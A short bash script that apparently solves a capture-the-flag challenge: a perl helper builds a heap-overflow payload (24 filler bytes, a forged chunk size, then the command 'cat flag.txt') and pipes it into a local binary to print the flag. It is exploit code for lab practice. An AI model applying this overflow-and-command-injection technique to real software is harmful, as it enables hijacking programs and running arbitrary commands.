#!/usr/bin/env bash
# 12 Heap overflow from a Kali terminal: 24 bytes of name, the next chunk's size field (0x21), new command.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
N=12; cd ../public/$N
pk() { perl -e 'print join "", map { /^s:(.*)/s ? $1 : /^z:(\d+)/ ? "\0" x $1 : /^A:(\d+)/ ? "A" x $1 : pack("Q<", hex) } @ARGV' -- "$@"; }
# pk builds one payload in a single write(): hex = 8-byte little-endian word, s:TEXT, z:N zero bytes, A:N letters
pk A:24 21 's:cat flag.txt' z:1 | ./chall | tee /tmp/o$N
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o$N | head -1)"
